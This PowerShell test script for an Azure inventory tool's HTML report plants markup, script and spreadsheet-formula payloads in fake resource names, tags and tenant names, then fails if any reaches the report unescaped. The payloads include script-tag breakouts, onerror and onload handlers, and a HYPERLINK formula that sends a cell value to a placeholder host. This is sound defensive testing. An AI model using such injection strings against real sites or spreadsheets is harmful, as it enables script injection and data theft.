<#
.Synopsis
Checks the HTML report against the real cache shape and against hostile inventory values.

.DESCRIPTION
Runs the Processing branch of the real Storage Accounts module on invented Resource Graph records (no Azure call is
involved in that branch), writes the cache file the same way Build-ARICacheFiles does, and builds the HTML report.
Resource names, tag values and a subscription name carry markup, script and spreadsheet-formula payloads. The script
fails if any payload reaches the file unescaped. Open the output in a browser to confirm they render as plain text.

.EXAMPLE
pwsh ./tools/Test-ARIHtmlReport.ps1 -OutFile ./hostile.html
#>
[CmdletBinding()]
param([string]$OutFile = (Join-Path $PWD 'ARI_Hostile_Test.html'))

$ErrorActionPreference = 'Stop'
$RepoRoot = Split-Path $PSScriptRoot -Parent
. (Join-Path $RepoRoot 'Modules' 'Private' '3.ReportingFunctions' 'Export-ARIHtmlReport.ps1')
$ModulesPath = Join-Path $RepoRoot 'Modules' 'Public' 'InventoryModules'
$Cache = Join-Path ([System.IO.Path]::GetTempPath()) ('ari-test-' + [guid]::NewGuid().ToString('N'))
New-Item -ItemType Directory -Path $Cache | Out-Null

$Payloads = @(
    '</script><script>window.__ari_pwned=1</script>',
    '<img src=x onerror="window.__ari_pwned=2">',
    '=HYPERLINK("http://example.invalid/?"&A1,"click")',
    '"><svg onload=window.__ari_pwned=3>',
    '<!-- --><script>window.__ari_pwned=4</script>'
)
$SubId = '00000000-0000-4000-8000-000000000001'
$Subs = @([PSCustomObject]@{ Id = $SubId; Name = 'sub <b>bold</b> & co' })
$Resources = for ($i = 0; $i -lt $Payloads.Count; $i++) {
    [PSCustomObject]@{
        id = "/subscriptions/$SubId/resourceGroups/rg-test/providers/Microsoft.Storage/storageAccounts/sttest$i"
        name = "sttest$i"; type = 'microsoft.storage/storageaccounts'; kind = 'StorageV2'; location = 'westeurope'
        resourceGroup = 'rg-test'; subscriptionId = $SubId; zones = $null
        sku = [PSCustomObject]@{ name = 'Standard_LRS'; tier = 'Standard' }
        tags = [PSCustomObject]@{ owner = $Payloads[$i]; costcenter = '=1+1' }
        properties = [PSCustomObject]@{
            creationTime = '2026-01-15T10:00:00Z'; minimumTlsVersion = $(if ($i % 2) { 'TLS1_0' } else { 'TLS1_2' })
            supportsHttpsTrafficOnly = [bool]($i % 2); allowBlobPublicAccess = [bool]($i % 2); allowSharedKeyAccess = $true
            accessTier = 'Hot'; publicNetworkAccess = 'Enabled'; primaryLocation = 'westeurope'; statusOfPrimary = 'available'
            networkAcls = [PSCustomObject]@{ defaultAction = 'Allow'; bypass = 'AzureServices'; ipRules = @(); virtualNetworkRules = @() }
            encryption = [PSCustomObject]@{ requireInfrastructureEncryption = $false }
        }
    }
}

# The real module, Processing branch only: same arguments Start-ARIProcessJob passes.
$Module = Join-Path $ModulesPath 'Storage' 'StorageAccounts.ps1'
$Rows = & ([scriptblock]::Create([System.IO.File]::ReadAllText($Module))) $null $Subs $true $Resources $null 'Processing' $null $null $null $null
if (-not $Rows) { throw 'The Storage Accounts module returned no rows.' }
@{ 'StorageAccounts' = @($Rows) } | ConvertTo-Json -Depth 40 | Out-File (Join-Path $Cache 'Storage.json')

try {
    $Result = Export-ARIHtmlReport -ReportCache $Cache -File $OutFile -InventoryModulesPath $ModulesPath -TenantName '<script>window.__ari_pwned=5</script>' -Scope 'hostile value test' -SubscriptionCount 1
}
finally { Remove-Item -LiteralPath $Cache -Recurse -Force }

$Html = [System.IO.File]::ReadAllText($OutFile)
$Data = [regex]::Match($Html, '(?s)<script id="ari-data" type="application/json">(.*?)</script>').Groups[1].Value
$Problems = @()
if ($Data -match '[<>]') { $Problems += 'data block contains a raw angle bracket' }
if (([regex]::Matches($Html, '<script')).Count -ne 2) { $Problems += 'unexpected number of script elements' }
if ($Html -notmatch "default-src 'none'") { $Problems += 'Content-Security-Policy is missing' }
if ($Html -match 'https?://(?!example\.invalid)[^\s"''<)]+' -and $Matches[0] -notmatch 'www\.w3\.org') { $Problems += ('external URL in file: ' + $Matches[0]) }
$Parsed = $Data | ConvertFrom-Json
$Sheet = $Parsed.sheets | Where-Object { $_.name -eq 'Storage Accounts' }
if (-not $Sheet) { $Problems += 'Storage Accounts sheet is missing' }
elseif (@($Sheet.rows).Count -ne @($Rows).Count) { $Problems += 'row count differs from the module output' }

if ($Problems) { throw ('HTML report test failed: ' + ($Problems -join '; ')) }
[PSCustomObject]@{ File = $Result.File; ModuleRows = @($Rows).Count; SheetRows = @($Sheet.rows).Count; Columns = @($Sheet.cols).Count; Rules = @($Sheet.rules).Count; Result = 'passed' }
